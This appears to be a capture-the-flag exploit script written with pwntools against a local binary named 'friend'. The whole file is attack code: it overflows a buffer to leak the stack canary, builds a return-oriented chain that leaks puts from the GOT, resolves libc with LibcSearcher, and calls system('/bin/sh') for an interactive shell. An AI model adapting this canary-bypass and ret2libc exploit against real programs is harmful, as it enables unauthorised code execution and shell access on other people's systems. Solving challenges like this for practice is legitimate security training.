from pwn import*
from LibcSearcher import*
context(os='linux',arch='amd64',log_level='debug')

p=process('./friend')
elf=ELF('./friend')


pop_rdi_ret=0x00000000004008a3 
plt_puts=elf.plt['puts']
got_puts=elf.got['puts']
_main=elf.symbols['main']
ret=0x00000000004005d6

payload=b'a'*32
p.sendline(payload)

p.recvuntil(b'a'*32)
#canary=p.recv(8)
#canary=canary.ljust(8,b'\x00')
#canary=u64(canary)-0xa'
canary=u64(p.recv(7).ljust(8,b'\x00'))

payload=b'a'*32+p64(canary)+b'a'*8+p64(pop_rdi_ret)+p64(got_puts)+p64(plt_puts)+p64(_main)
p.sendline(payload)
puts_addr=u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
#puts_addr=u64(p.recvuntil(b"\x7f")[-6:].ljust(8,b'\x00'))
print(hex(puts_addr))
libc=LibcSearcher('puts',puts_addr)
libc_base=puts_addr-libc.dump('puts')
system_addr=libc_base+libc.dump('system')
_bin_sh_addr=libc_base+libc.dump('str_bin_sh')

payload=b'a'*32+p64(canary)+b'a'*8+p64(pop_rdi_ret)+p64(_bin_sh_addr)+p64(ret)+p64(system_addr)
p.sendline(payload)
p.interactive()



